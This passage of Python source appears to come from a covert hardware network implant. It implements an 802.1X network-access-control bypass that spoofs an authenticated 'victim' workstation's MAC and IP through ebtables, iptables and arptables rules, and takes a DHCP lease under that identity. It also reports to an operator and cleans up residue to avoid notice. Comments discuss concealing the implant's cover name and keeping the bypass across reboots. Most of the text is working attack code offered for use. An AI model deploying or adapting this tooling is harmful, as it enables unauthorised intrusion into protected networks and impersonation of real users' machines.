            f"ebtables -t nat -A POSTROUTING -s {self.implant_mac} "
            f"-o {self.upstream} -j snat --to-source {self.victim_mac}"
        )

        # Also rewrite on bridge interface (for locally-originated traffic)
        _run_quiet(
            f"ebtables -t nat -A POSTROUTING -s {self.implant_mac} "
            f"-o {self.bridge} -j snat --to-source {self.victim_mac}"
        )

        # Victim's real traffic passes through untouched (bridge forwards normally)
        # But traffic destined for the implant gets rewritten to our real MAC
        if self.gateway_mac:
            _run_quiet(
                f"ebtables -t nat -A PREROUTING -i {self.upstream} "
                f"-s {self.gateway_mac} -d {self.victim_mac} "
                f"-j dnat --to-destination {self.implant_mac}"
            )

        # ── iptables: L3 NAT so implant shares the victim's IP ──
        if self.victim_ip:
            _run_quiet(
                f"iptables -t nat -A POSTROUTING -o {self.bridge} "
                f"-p tcp -j SNAT --to {self.victim_ip}:{self.nat_port_range}"
            )
            _run_quiet(
                f"iptables -t nat -A POSTROUTING -o {self.bridge} "
                f"-p udp -j SNAT --to {self.victim_ip}:{self.nat_port_range}"
            )
            _run_quiet(
                f"iptables -t nat -A POSTROUTING -o {self.bridge} "
                f"-p icmp -j SNAT --to {self.victim_ip}"
            )
            # `_snat_ip` is already set, above the delete-before-add:
            # see there for why it cannot be set here.
            logger.info("iptables SNAT to %s:%s", self.victim_ip, self.nat_port_range)

        # ── arptables: rewrite ARP source to victim MAC ──
        _run_quiet(
            f"arptables -A OUTPUT -o {self.bridge} "
            f"--opcode request -j mangle --mangle-mac-s {self.victim_mac}"
        )
        _run_quiet(
            f"arptables -A OUTPUT -o {self.bridge} "
            f"--opcode reply -j mangle --mangle-mac-s {self.victim_mac}"
        )

        self._go_live()

        # **"can", not "does".** This said "NAC bypass active" at the
        # end of `apply_rewrite_rules`, one phase before `_phase`
        # becomes `"active"` -- measured, it was logged for a sequence
        # that was then torn down because `configure_network` could not
        # give the bridge an address. The rewrite rules really are in
        # at this point and the MAC really has moved; what is not yet
        # true is that anything can leave.
        logger.info("Bridge now wears %s and the rewrite rules are in; "
                    "whether anything can leave under %s is decided next",
                    self.victim_mac, self.victim_ip or "an address from DHCP")
        # **And say so.** This fell off the end returning None, which
        # `_run_sequence`'s new `if not self.apply_rewrite_rules(): return`
        # read as a failure -- so on every *successful* take the sequence
        # stopped before `configure_network`, and the bridge was left
        # with the host's MAC, nine rewrite rules, and no address and no
        # default route. `bridge_tap.setup_bridge` gives it none either,
        # so that call is the only thing in this implant that ever
        # addresses the bridge: the one irreversible move on the ladder
        # was made, the one-shot spent, the record saying it worked, and
        # the channel the whole feature exists to restore absent.
        return True

    def configure_network(self) -> bool:
        """Give the bridge an IP address (DHCP or static victim IP).

        **Whether it did.** This answered `None` on all four paths --
        three of them saying "the identity is taken and nothing can
        leave under it" -- and `_run_sequence` discarded it. So the
        whole irreversible rung finished, `_phase` stayed `"active"`,
        and `main.py` read that phase as its one durable statement that
        the move worked: `trigger.taken(..., started=True)`, the
        operator line "this implant's traffic now leaves as <host>",
        the restore armed to re-run the sequence at every boot, the
        one-shot spent -- over a bridge with the host's MAC and no
        address, or an address and no default route. The only
        contradicting evidence was one ERROR line in a journal nobody
        can reach.
        """
        address = gateway = ""
        if self.victim_ip and self.gateway_ip:
            # **The prefix is derived when /24 would not reach the
            # gateway, and only within one segment.** `/24` is kept
            # whenever the gateway is inside it, which is the ordinary
            # case; a gateway outside it gets the longest prefix that
            # holds both, because otherwise `ip route replace` answers
            # "Nexthop has invalid gateway" and the rung completes with
            # no default route.
            #
            # A derivation wider than `_NAC_WIDEST_SEGMENT` is refused
            # rather than used: see that constant. The static pair is
            # then dropped and the DHCP arm below runs, which has a
            # real mask and a real router to read instead of a derived
            # one.
            covering = _covering_prefix(self.victim_ip, self.gateway_ip)
            if covering is None:
                # **The two addresses are the same one.** `victim_ip`
                # and `gateway_ip` both come from `_discover_via_arp`,
                # which validates each with `_is_ipv4` and refuses
                # `0.0.0.0`, so this is the only cause left -- a second
                # MAC claiming the host's address, which is a forged
                # frame or a duplicate-address conflict.
                #
                # It used to fall through to `/24` and
                # `ip route replace default via <the bridge's own
                # address>`, which the kernel **accepts**: measured,
                # exit 0, `default via 10.0.0.1 dev br0` with
                # `10.0.0.1/24` on br0, and `ip route get 8.8.8.8`
                # answering `dev br0 src 10.0.0.1`. A default route to
                # itself. `_route_taken` set, `configure_network`
                # answering True, the rung recorded as a take, and not
                # one packet able to leave -- the same shape as the
                # too-wide derivation below, at a different input.
                logger.error(
                    "nac_bypass: the address ARP offered as the gateway is "
                    "%s, which is the host's own address -- a forged frame "
                    "or a duplicate-address conflict, and a default route "
                    "to this bridge itself. Asking DHCP as %s instead",
                    self.gateway_ip, self.victim_mac)
            elif covering < _NAC_WIDEST_SEGMENT:
                logger.error(
                    "nac_bypass: %s and the address ARP offered as the "
                    "gateway, %s, share only a /%d -- wider than any one "
                    "broadcast domain, so that address is not this "
                    "segment's gateway and no netmask derived from it is "
                    "real. Asking DHCP as %s instead",
                    self.victim_ip, self.gateway_ip, covering,
                    self.victim_mac)
            else:
                bits = 24 if covering >= 24 else covering
                address = "%s/%d" % (self.victim_ip, bits)
                gateway = self.gateway_ip
                logger.info("Static IP %s gw %s on %s",
                            address, gateway, self.bridge)
        if not address and self._snat_ip:
            # **And the rules that named the address just discarded come
            # off.** `apply_rewrite_rules` installs three `iptables
            # SNAT --to <victim_ip>` rules one phase earlier, and both
            # refusals above mean the bridge will not hold that
            # address: every packet then left rewritten to an address
            # that is not there. Measured on a real kernel with a real
            # bridge: 0% packet loss without the rule, **100% with
            # it** -- so the rung reported a take, spent the one-shot,
            # and dropped all of its own traffic.
            #
            # `_snat_ip` is cleared as well as the rules deleted, so
            # `_own_nat_rules` stops naming them: a teardown that claims
            # to undo a rule nobody added is what that ledger exists to
            # prevent.
            logger.error(
                "nac_bypass: the three SNAT rules to %s are being removed, "
                "because this sequence is not giving the bridge that "
                "address after all -- left in place they rewrite every "
                "packet to an address the bridge does not hold",
                self._snat_ip)
            for command, spec in self._snat_rules():
                _run_quiet("%s -D %s" % (command, spec))
            self._snat_ip = None
        if not address:
            # **`if not address` and not `else`**, so this arm is the
            # fallback for a static pair this sequence does not believe
            # as well as for one it never had.
            logger.info("Running DHCP on %s (MAC already spoofed)", self.bridge)
            # **Its own pid and lease files, one attempt, and no script.**
            #
            # The files, because both of this feature's DHCP clients used
            # dhclient's defaults and so shared `/var/run/dhclient.pid`
            # -- and `dhclient -r` ends whatever that file names. The
            # radio rung runs a client of its own and can run *after*
            # this one, so the release in `stop()` ended the radio's
            # client and left this one, which leased the host's address
            # back twenty seconds after the teardown whose line says the
            # bridge is transparent again.
            #
            # `-1` rather than `-nw`, because `-nw` detaches: a daemon
            # holding a lease taken under the host's MAC, which nothing
            # stopped and which renewed for the life of the device.
            #
            # `-sf /bin/true` and the lease read by hand, because
            # dhclient's own script answers a **release** with
            # `ip -4 addr flush dev <iface>` -- every address on the
            # bridge, including the one `configs/raccoon.yaml` tells an
            # operator to manage this implant on, with nothing able to
            # put it back. The same script is also what rewrote
            # `/etc/resolv.conf`, which the page had to list as a residue
            # nothing could undo; with no script there is nothing to
            # undo.
            got = _run_quiet(
                # `-cf /dev/null` for the reason the radio rung states
                # in full: Debian's dhclient.conf sends the system
                # hostname in option 12, measured, so this sequence
                # announced the implant's cover name as the identity it
                # had just taken -- a second name for the host's own MAC
                # on the network that authenticated it.
                f"dhclient -1 -cf /dev/null -sf /bin/true "
                f"-pf {_NAC_DHCP_PID} "
                f"-lf {_NAC_DHCP_LEASE} {self.bridge}",
                timeout=_NAC_DHCP_TIMEOUT,
            )
            # **Gated on the client's own answer**, which this discarded.
            # `-1` exits 2 having obtained nothing, and the lease file
            # outlives a unit restart -- `/run` is cleared by a reboot and
            # `raccoon-implant.service` restarts always, with the rung-4
            # restore re-running this sequence at every start. So a failed
            # acquire read the *previous* run's record, which `dhclient
            # -r` leaves in place complete with its address and router,
            # and installed an address the server believes is free onto an
            # 802.1X port under the host's MAC -- then pointed the
            # device's only default route at a gateway it had just spent
            # sixty seconds proving it could not reach. `_egress_radio`
            # gates the identical read on the identical exit code twenty
            # lines of comment away.
            if not got:
                logger.error(
                    "dhclient obtained no lease on %s, so nothing was "
                    "configured: the identity is taken and nothing can "
                    "leave under it. Any record left in %s is a previous "
                    "run's and is not used",
                    self.bridge, _NAC_DHCP_LEASE)
                return False
            self._lease_taken = True
            leased, prefix, router = _lease_fields(_NAC_DHCP_LEASE)
            if not leased or not router:
                logger.error(
                    "The DHCP lease named no address and gateway this "
                    "sequence could use, so %s has neither: the identity "
                    "is taken and nothing can leave under it",
                    self.bridge)
                return False
            address, gateway = "%s/%d" % (leased, prefix), router
            logger.info("DHCP lease %s gw %s on %s",
                        address, gateway, self.bridge)

        # **What `ip route replace` is about to delete**, added to what
        # the bridge bounce already took, so that `stop()` can put both
        # back. `replace` deletes whatever default route the main table
        # holds -- which can be this implant's own way off the box -- and
        # a teardown that deleted only the route it added left the device
        # with none at all: "the predecessor design's hardest anti-goal",
        # in this project's own words, reached by the teardown. `add`
        # instead is not the answer either: it fails with "File exists"
        # and then nothing leaves under the identity this rung just took.
        self._adopt_displaced("configure_network")

        # `replace` and not `add`, and **no flush**. The flush that stood
        # here deleted every address on the bridge; `replace` is also what
        # makes a second run idempotent, and the restore runs one at every
        # boot.
        _run_quiet(f"ip addr replace {address} dev {self.bridge}")
        # **And the route's answer is read.** It was discarded, so a
        # refused `ip route replace` -- which a gateway off the bridge's
        # prefix produces, measured -- still recorded the route as
        # installed and let the sequence report a take that had no way
        # out. The address is still remembered either way: it is on the
        # bridge, and `stop()` has to take it off.
        routed = _run_quiet(f"ip route replace default via {gateway} "
                            f"dev {self.bridge}")
        # **Remembered, because `stop()` has to undo exactly this.** Not
        # re-derived there from `victim_ip`: a teardown that guessed would
        # delete an address this method never added, and on the DHCP arm
        # there is no `victim_ip` to guess from at all.
        self._address_taken = address
        if not routed:
            logger.error(
                "nac_bypass: the default route via %s was refused on %s "
                "with %s on it, so this implant has the host's identity "
                "and no way out. A gateway outside the bridge's prefix is "
                "the usual cause; the teardown has nothing to undo here "
                "because nothing was installed", gateway, self.bridge,
                address)
            return False
        self._route_taken = gateway
        if gateway not in self._routes_taken:
            self._routes_taken.append(gateway)
        return True

    # ── Lifecycle ──

    def start(self):
        """Run the full NAC bypass sequence in a background thread."""
        self._running = True
        t = threading.Thread(target=self._run_sequence, daemon=True, name="nac-bypass")
        t.start()

    def _run_sequence(self):
        try:
            self.enable_eapol_forwarding()

            logger.info("Waiting %ds for 802.1X auth to complete...",
                        _NAC_AUTH_PAUSE)
            time.sleep(_NAC_AUTH_PAUSE)

            if not self._running:
                logger.info("NAC bypass was stopped before discovery; the "
                            "bridge remains transparent")
                return

            if not self.discover_hosts():
                logger.error("Host discovery failed — bridge remains transparent")
                return

            # **`stop()` can stop it, and this is what makes that true.**
            # `stop()` sets `_running` false and tears down whatever is
            # installed; nothing here read the flag, so a caller that
            # stopped the bypass during discovery -- which runs tcpdump
            # for up to a minute after the MAC is known -- had the rules
            # applied afterwards anyway, on the identity it had just
            # refused. The way out's rung 4 restore does exactly that
            # when it finds a different host on the port than the one its
            # arithmetic priced, and the refusal was a no-op.
            if not self._running:
                logger.info("NAC bypass was stopped after discovering %s, "
                            "so no rewrite rule was applied and this "
                            "implant's own MAC is unchanged", self.victim_mac)
                return

            if not self.apply_rewrite_rules():
                return
            # One more read, because `configure_network` is the other
            # half of taking the identity: it puts the host's own address
            # and default route on the bridge when discovery learned
            # them, and asks DHCP for one as that host when it did not.
            # A refusal that landed between these two calls was a refusal
            # that still did that.
            if not self._running:
                logger.info(
                    "NAC bypass was stopped once the rewrite rules were in, "
                    "so no address was requested as %s and everything is "
                    "being torn down", self.victim_mac)
                self.stop()
                return
            # **And its answer is read.** It was discarded, and it
            # reports failure on four paths -- no lease, a lease naming
            # no usable pair, a default route the kernel refused, and a
            # static pair whose derived netmask is wider than any
            # segment. Each of those leaves the bridge wearing the
            # host's MAC with no way to use it, and `_phase` was still
            # `"active"`, so `main.py` wrote `started: true`: the one
            # durable record of the irreversible move saying it worked,
            # the restore armed to re-run the sequence at every boot,
            # the one-shot spent, and the operator told "this implant's
            # traffic now leaves as <host>".
            #
            # `stop()` and not a bare `return`, for the reason the
            # read-back failure above gives: it ends at `_phase =
            # "idle"` with this implant's own MAC back on the bridge,
            # which is both the honest record and the smaller residue
            # than the host's MAC on a port with no traffic to justify
            # it. A teardown that cannot finish answers `"failed"` and
            # says what it left.
            if not self.configure_network():
                logger.error(
                    "nac_bypass: the identity was taken and the bridge "
                    "could not be given an address and a route to use it "
                    "with, so the sequence is being torn down rather than "
                    "recorded as a take: nothing would have left under %s",
                    self.victim_mac)
                self.stop()
                return

            # **Told, not trusted.** This sat inside the blanket `except`
            # below, after the identity had been taken and `_phase` set
            # to `"active"` -- so any notifier raise, a misconfigured
            # webhook or a missing dependency in a trimmed venv, made
            # the journal's last line read "NAC bypass failed: No module
            # named 'requests'" about a sequence that had taken the
            # host's identity. Measured. `main.py:_watch` still wrote
            # `trigger.taken(..., started=True)`, so the record and the
            # log contradicted each other on the one irreversible move
            # -- and the log is what an operator reads first.
            try:
                from software.notifications import get_notifier
                notifier = get_notifier()
                if notifier:
                    notifier.notify(
                        "nac_bypass",
                        "NAC bypass active",
                        victim_mac=self.victim_mac,
                        victim_ip=self.victim_ip or "unknown",
                        gateway_mac=self.gateway_mac or "unknown",
                        gateway_ip=self.gateway_ip or "unknown",
                    )
            except Exception as exc:
                logger.warning(
                    "nac_bypass: the identity was taken and the "
                    "notification could not be sent (%s). The sequence "
                    "itself succeeded", exc)

            # **Here, and not before `configure_network`.** See the
            # `"spoofed"` phase in `apply_rewrite_rules`: `main.py`
            # reads this as the one durable statement that the move
            # worked, so it may only be true once the bridge has an
            # address and a route to use the identity with.
            self._phase = "active"
            logger.info("NAC bypass sequence complete")
        except Exception as e:
            logger.error("NAC bypass failed: %s", e, exc_info=True)

    def _own_nat_rules(self):
        """Every NAT rule this object installs, as `(command, spec)`.

        **One ledger, read by the install and by the teardown**, because
        the teardown used to be `ebtables -t nat -F` plus `iptables -t
        nat -F`: a flush of two whole tables on a device where nothing
        reserves them. An operator's `-t nat -A POSTROUTING -j
        MASQUERADE` for their own uplink, a DNAT for a listener, or an
        earlier module's rule went with it, and the only record of a
        flushed rule is the rule. The same ruling `_displaced_routes`
        makes about the main table's default and `_RADIO_RULE_PREF`
        makes about table 100's rules: name what you installed, and
        delete that.

        The install deletes before it adds for the same reason, which is
        also what the flush there was for: a repeat must not leave two
        copies, and `ebtables`/`iptables` have no `replace` that keys on
        a rule's own words.

        **Conditioned per group, exactly as the install is**, and that
        is the correction rather than the design. One blanket `if not
        self.implant_mac or not self.victim_mac: return []` stood here,
        while `apply_rewrite_rules` gates the three iptables SNATs on
        `victim_ip` **alone** -- they name no MAC at all. So with
        `implant_mac` None, which is what `_get_iface_mac` answers for
        an upstream NIC that is not there under its configured name,
        and which `discover_hosts` does not check:

          * the two ebtables SNATs went in as `-s None` and were
            refused -- measured, `ebtables v1.8.9 (nf_tables): Problem
            with specified source mac 'None'`, exit 2;
          * the three `iptables -t nat -A POSTROUTING -o <bridge> -p
            tcp/udp/icmp -j SNAT --to <victim-ip>` went in and were
            **accepted** -- measured, exit 0;
          * and this ledger answered `[]`, so the teardown deleted none
            of them, `_teardown_left` stayed empty and the answer was
            `torn-down`.

        Three rules rewriting every packet leaving the bridge to an
        authenticated workstation's address, left behind by the
        teardown, with every record saying the device was clean.

        So each group carries the install's own condition and no other.
        A `-D` for an absent rule is a refusal `_run_quiet` swallows
        either way, so the conditions are about not *claiming* to undo
        something rather than about the commands -- but a group this
        list drops is a group nothing deletes, which is why they have to
        match.
        """
        rules = []
        if self.implant_mac and self.victim_mac:
            rules.extend([
                ("ebtables -t nat",
                 "POSTROUTING -s %s -o %s -j snat --to-source %s"
                 % (self.implant_mac, self.upstream, self.victim_mac)),
                ("ebtables -t nat",
                 "POSTROUTING -s %s -o %s -j snat --to-source %s"
                 % (self.implant_mac, self.bridge, self.victim_mac)),
            ])
            if self.gateway_mac:
                rules.append(
                    ("ebtables -t nat",
                     "PREROUTING -i %s -s %s -d %s -j dnat --to-destination %s"
                     % (self.upstream, self.gateway_mac, self.victim_mac,
                        self.implant_mac)))
        rules.extend(self._snat_rules())
        return rules

    def _snat_rules(self, address=None):
        """The three L3 SNAT rules, as `(command, spec)`, or none.

        **Keyed on `_snat_ip` and not on `victim_ip`.**
        `apply_rewrite_rules` installs these one phase *before*
        `configure_network` decides whether the static pair is
        believable, and that decision can now refuse it -- a derivation
        wider than one segment, or a gateway at the host's own address
        -- and take a DHCP lease instead. The rules then rewrote every
        packet's source to an address the bridge does not hold.
        Measured on a real kernel with a real bridge: 0% packet loss
        without the rule, **100% with it**. So `configure_network`
        takes them off when it refuses, and this ledger stops naming
        them, because a teardown that claims to undo a rule nobody
        added is the thing this list exists to prevent.
        """
        target = self._snat_ip if address is None else address
        if not target:
            return []
        rules = []
        for protocol in ("tcp", "udp"):
            rules.append(
                ("iptables -t nat",
                 "POSTROUTING -o %s -p %s -j SNAT --to %s:%s"
                 % (self.bridge, protocol, target, self.nat_port_range)))
        rules.append(
            ("iptables -t nat",
             "POSTROUTING -o %s -p icmp -j SNAT --to %s"
             % (self.bridge, target)))
        return rules

    def _snat_shapes(self):
        """The *match* half of this rung's own three SNAT specs.

        Derived from `_snat_rules` rather than written out, so the two
        cannot drift: a residue reader with a hand-written shape stops
        recognising the rules the moment the installer changes one.

        Each shape is every token of the spec except the chain name and
        the address -- `('-o', 'br0', '-p', 'tcp', '-j', 'SNAT')` and
        its two siblings. That is exactly the question
        `_identity_rules_left` has to ask when it cannot match the
        address: **is this one of our rules, whoever's address it
        names?** The target is part of the shape, so no separate
        `-j SNAT` test is needed anywhere -- two of those stood here
        and each made the other's mutation survive, which is what
        doubly guarded code looks like from the outside.
        """
        shapes = []
        for _command, spec in self._snat_rules(address="0.0.0.0"):
            tokens = spec.split()
            shapes.append(tuple(tokens[1:tokens.index("--to")]))
        return shapes

    @staticmethod
    def _rule_shape(line):
        """A printed `iptables -S` SNAT rule's tokens, minus the address.

        `iptables -t nat -S` writes `--to-source` where the spec says
        `--to`, and prefixes `-A <chain>`; a line without `--to-source`
        is not a source rewrite and has no shape here. Measured against
        real `iptables` output.

        **And the target's own shape counts.** This rung writes a
        *single* address, with a port range for tcp and udp and bare
        for icmp. An operator's `--to-source 10.9.9.9-10.9.9.20` is an
        address **range**, which this rung never writes, and it matched
        -- measured, and `main.py:_stop_the_sequence` turns any
        non-empty residue list into `"failed"`, so on a device with an
        operator's own SNAT range on the bridge every rung-4 teardown
        reported failure for ever and attributed their rule to this
        implant. A range is refused by the one character that can only
        be in a range: the `-` between two addresses.
        """
        tokens = line.split()
        if "--to-source" not in tokens:
            return None
        target = tokens[tokens.index("--to-source") + 1:]
        if not target or "-" in target[0].split(":")[0]:
            return None
        return tuple(tokens[2:tokens.index("--to-source")])

    def _drop_own_nat_rules(self):
        """Delete this object's own NAT rules. Leaves everything else."""
        for command, spec in self._own_nat_rules():
            _run_quiet("%s -D %s" % (command, spec))

    # `(command, which marker to look for, how to name it in a log)`.
    _RULE_CHAINS = (
        ("ebtables -t nat -L POSTROUTING", "mac", "ebtables nat POSTROUTING"),
        ("ebtables -t nat -L PREROUTING", "mac", "ebtables nat PREROUTING"),
        ("iptables -t nat -S POSTROUTING", "ip", "iptables nat POSTROUTING"),
        ("arptables -S OUTPUT", "mac", "arptables OUTPUT"),
    )

    def _identity_rules_left(self):
        """Chains that still name the host's MAC or IP, as sentences.

        **The answer to the rule deletes, which cannot come from their
        exit status.** Every other teardown step reads `_run_quiet`'s
        bool; these eight cannot, because measured on a real kernel a
        `-D` answers exit 1 with the *same* sentence -- "Bad rule (does
        a matching rule exist in that chain?)" -- for a rule that is
        absent, for an unknown chain, and under `xtables` lock
        contention. An absent rule is the **normal** case here (a second
        `stop()`, or a sequence that refused before the rules went in),
        so turning a refusal into a residue claim would report `failed`
        for every ordinary repeat teardown. That is worse than saying
        nothing.

        So the question is asked of the tables instead, once per chain
        rather than once per rule: is the *host's* identity still being
        written by anything in them? `ebtables -C` is not a check at all
        -- it is `--change-counters`, measured: "The command -C needs at
        least 2 arguments" -- and a text match against each rule's own
        words is not available either, because the tools reprint them:
        `arptables` turns `--opcode request` into `--opcode 1`, and
        `ebtables` turns `--to-source` into `--to-src ... --snat-target
        ACCEPT`. The host's MAC and IPv4 address survive that reprinting
        verbatim, which is why they are the marker.

        This is deliberately a question about the *host's identity* and
        not about this object's bookkeeping: it catches a delete the
        kernel refused, and equally a rule this object installed and
        `_own_nat_rules` does not know about -- the drift that left three
        `iptables` SNATs behind with an empty ledger. A rule an operator
        wrote that happens to name the same address is reported too, and
        that is the right way round: the sentence says what is still on
        the device, not whose it is.

        A tool that is not installed answers nothing, and nothing is
        claimed: `apply_rewrite_rules` runs the same binary, so a rule
        it could not add is not residue either.
        """
        # **Lower-cased on this side only.** `ebtables` and `arptables`
        # normalise a MAC to lower case on output even when it was
        # entered upper case -- measured -- so the listing never needs
        # folding; `victim_mac` does, because `_discover_downstream_mac`
        # lower-cases what it returns but a MAC from configuration or
        # read back from `ip link` need not be.
        marks = {"mac": (self.victim_mac or "").lower(),
                 "ip": self.victim_ip or ""}
        left = []
        for command, kind, name in self._RULE_CHAINS:
            mark = marks[kind]
            if kind != "ip" and not mark:
                # A MAC chain with no MAC: nothing was written under an
                # identity this object does not have, searching for the
                # string "None" would match a chain that merely
                # mentions it, and these chains hold nothing else of
                # this rung's.
                continue
            try:
                r = _run(command, check=False)
            except (OSError, subprocess.SubprocessError) as exc:
                logger.debug("%s could not be read: %s", command, exc)
                continue
            printed = r.stdout or ""
            if kind != "ip":
                if mark in printed:
                    left.append(
                        "%s still names %s, so this device is still "
                        "rewriting traffic under the host's identity"
                        % (name, mark))
                continue
            # **The SNAT chain is read by shape, always.** Matching the
            # address alone was blind in both of the cases that matter,
            # measured on a real kernel with the rules really in the
            # table: with `victim_ip` None -- what a quiet ARP window
            # routinely leaves -- the chain was not read at all, and
            # with `victim_ip` set to anything *other* than the address
            # in the leftover rule it was read and nothing matched. A
            # host whose DHCP lease moved between two runs produces
            # exactly the second case: `Restart=always` plus the rung-4
            # restore give process 2 a different address,
            # `_drop_own_nat_rules` deletes the rules for the new one,
            # and process 1's three survive the climb **and** the
            # teardown while `_teardown_left` is empty, `status` says
            # `failed` of nothing, and the operator line says the
            # bypass "has been torn down" over a kernel still rewriting
            # every packet leaving the bridge to an authenticated
            # workstation's address. This file's own measurement for
            # that state: 0% packet loss without the rule, 100% with
            # it.
            #
            # The shape comes from `_snat_rules`, so only this rung's
            # own three specs are claimed -- an operator's
            # `MASQUERADE`, or a plain `-o <bridge> -j SNAT` with no
            # protocol, is none of them. And the device is compared as
            # a **token**: `("-o %s" % self.bridge) in line` is a
            # substring test, and measured, it reported an operator's
            # rule on `br01` as this rung's residue. `_route_through`
            # five screens away already had the right reader.
            shapes = self._snat_shapes()
            named = False
            for line in printed.splitlines():
                if self._rule_shape(line) not in shapes:
                    continue
                if mark and mark in line:
                    # One sentence per chain for the address this
                    # process took: three identical lines say no more
                    # than one and read as three separate problems.
                    if not named:
                        named = True
                        left.append(
                            "%s still names %s, so this device is still "
                            "rewriting traffic under the host's identity"
                            % (name, mark))
                else:
                    left.append(
                        "%s still holds %s, which is one of this rung's "
                        "own rules under an address this process never "
                        "took -- an earlier run of it installed that, and "
                        "nothing here can name whose address it is"
                        % (name, line.strip()))
        return left

    def stop(self):
        """Remove all rewrite rules and restore original state.

        **What did not come off is kept, and said.** `_run_quiet`
        answers a bool and every command here that undoes the *identity*
        threw it away, zeroed its own `_*_taken` field, and fell through
        to one unconditional "original MAC restored, bridge transparent".
        Measured on a real kernel, with the bridge wearing the victim's
        MAC and its address and the kernel refusing the restore: the
        bridge kept both, the log claimed otherwise,
        `_stop_the_sequence` answered `torn-down`, the operator clause
        said "has been torn down", and because every field was cleared a
        second `stop()` could put nothing back.

        That is the one irreversible rung leaving the device wearing an
        authenticated workstation's MAC *and* its IP on an 802.1X port
        -- a second address on a port that has seen one, which this file
        calls a NAC violation -- with three records saying it did not.
        `_route_displaced` three screens down already carries the
        ruling: "a route the teardown cannot put back must not be one it
        claims to have kept, and the only way to keep that promise
        against a printer nobody here controls is to look at what the
        kernel said." It was applied to the routes and to nothing else.
        """
        self._running = False
        logger.info("Tearing down NAC bypass rules")
        # What is still on the bridge when this returns. Read by
        # `main.py:_stop_the_sequence`, which turns a non-empty list into
        # its `"failed"` answer -- an answer that already existed and was
        # reachable only when `stop()` *raised*.
        # **One teardown at a time.** Two can overlap: `_run_sequence`
        # calls `stop()` when `configure_network` fails, that `stop()`
        # runs `dhclient -r` under a 90 s timeout, and the rung-4
        # poller's deadline then calls `stop()` again from its own
        # thread. Measured on a real kernel with a slow release: the
        # second entry reset this list, both appended to it, and the
        # operator was told **two** things were left where one was --
        # and two `dhclient -r` ran for one lease against one `-pf`
        # file. The lock makes the second wait for the first, which
        # then finds nothing left to undo and says so.
        with self._teardown_lock:
            return self._stop_once()

    def _stop_once(self):
        """One teardown, holding `_teardown_lock`. See `stop`."""
        self._teardown_left = []

        # **By name, not by flushing the table.** `ebtables -t nat -F`
        # and `iptables -t nat -F` took every NAT rule on the device --
        # an operator's MASQUERADE for their own uplink, a DNAT for a
        # listener -- and nothing here could put one back, while the
        # answer said the sequence had been restored.
        self._drop_own_nat_rules()
        # Flush arptables mangle rules but keep filter intact -- and
        # **only when there was a host to mangle for.** With
        # `victim_mac` None these two ran as the literal string "None",
        # which matches nothing and is one more command to fail on a
        # device without `arptables`; the rules themselves only exist
        # once `apply_rewrite_rules` has a MAC.
        if self.victim_mac:
            _run_quiet(
                f"arptables -D OUTPUT -o {self.bridge} "
                f"--opcode request -j mangle --mangle-mac-s {self.victim_mac}"
            )
            _run_quiet(
                f"arptables -D OUTPUT -o {self.bridge} "
                f"--opcode reply -j mangle --mangle-mac-s {self.victim_mac}"
            )
        # **And then the tables are asked.** The eight deletes above are
        # the only teardown steps whose answer this method cannot read
        # -- measured, a `-D` exits 1 with the same sentence whether the
        # rule was absent or could not be removed -- so the question is
        # put to the chains instead. See `_identity_rules_left`.
        self._teardown_left.extend(self._identity_rules_left())

        # ── The other half of the identity: the address ──
        #
        # `configure_network` gives the bridge the host's own IP and
        # default route, or asks DHCP for a lease as that host. Nothing
        # here undid any of it, and `ip link set <bridge> down` does not
        # drop an IPv4 address -- so after a teardown whose own line says
        # "bridge transparent" the implant still answered ARP for the
        # authenticated workstation's address under a second MAC and
        # sourced its traffic from it. That is this page's own definition
        # of a NAC violation, produced by the teardown meant to avoid
        # one.
        #
        # Exactly what was added, in the reverse order, and while the
        # bridge still wears the host's MAC: a DHCP release has to come
        # from the address that holds the lease.
        if self._lease_taken:
            # Releases the lease and ends the detached client, which was
            # renewing for the life of the device. The release may not
            # reach the server -- `_go_silent`'s rules may still be in --
            # and that is the smaller residue: a lease held until it
            # expires, against a client that renews for ever. The pid
            # and lease files are this client's own, so this cannot end
            # the radio rung's client instead, which is what the shared
            # defaults did.
            # **Bounded, like the acquire.** `_run_quiet`'s own
            # docstring says `timeout` is for "the one command here that
            # waits on the network: `dhclient` in the foreground ... a
            # `subprocess.run` with no deadline cannot be interrupted at
            # all, so a wedged client would leave the identity
            # half-taken for ever." The acquire passes it; this release
            # did not, so a wedged release blocked the teardown past
            # the unit's `TimeoutStopSec` and systemd killed it in the
            # middle.
            if _run_quiet(
                f"dhclient -r -cf /dev/null -sf /bin/true "
                f"-pf {_NAC_DHCP_PID} "
                f"-lf {_NAC_DHCP_LEASE} {self.bridge}",
                timeout=_NAC_DHCP_TIMEOUT,
            ):
                self._lease_taken = False
            else:
                self._teardown_left.append(
                    "the DHCP lease taken as the host is not released, and "
                    "this rung's client may still be renewing it")
        if self._route_taken:
            # **The same question the loop below asks, for the branch
            # that actually runs in the field.** This recorded residue
            # from `_run_quiet`'s exit status, which is the thing the
            # readback exists to replace -- and the readback was wired
            # only into the loop twenty lines down, which this file
            # declares unreachable in production. So the live path kept
            # the defect the fix was for. Measured on a real bridge:
            # after anything replaces this rung's default, its `del`
            # answers "RTNETLINK answers: No such process" and the
            # teardown recorded "the default route this rung added
            # through br0 is still in the main table" about a route
            # that was gone, kept `_route_taken`, and so answered
            # `failed` on every later stop.
            _run_quiet(f"ip route del default via {self._route_taken} "
                       f"dev {self.bridge}")
            if self._routes_a_default_through(self._route_taken):
                # **And the sentence names the gateway**, as the loop's
                # does. An operator reading `_teardown_left` from the
                # path that runs could not tell which route was left.
                self._teardown_left.append(
                    "the default route this rung added through %s via %s is "
                    "still in the main table"
                    % (self.bridge, self._route_taken))
            else:
                if self._route_taken in self._routes_taken:
                    self._routes_taken.remove(self._route_taken)
                self._route_taken = None
        # **And every other gateway this object remembers.** `stop()`
        # deleted only `_route_taken`, the newest, while
        # `_adopt_displaced` filters on the whole of `_routes_taken` --
        # so an older entry was excluded from the ledger for ever *and*
        # never deleted from the kernel, with nothing naming it in
        # `_teardown_left`. One field got the fix and its sibling list
        # did not, which is this review's commonest species.
        #
        # **The kernel is read back, which is this file's own rule.**
        # The first version of this loop recorded residue from the
        # `del`'s exit status, and `configure_network` installs its
        # route with `ip route replace` -- which *removes* the older
        # default. Measured on a real bridge: after two climbs with
        # different gateways the first route is already gone, the `del`
        # answers "RTNETLINK answers: No such process" with exit 2, and
        # the loop then logged "this implant is NOT transparent" about a
        # route that was not there, left `_phase` at `"failed"` and
        # `_installed` true, and kept the gateway so **every later stop
        # repeated it**. That is "the teardown could never converge" --
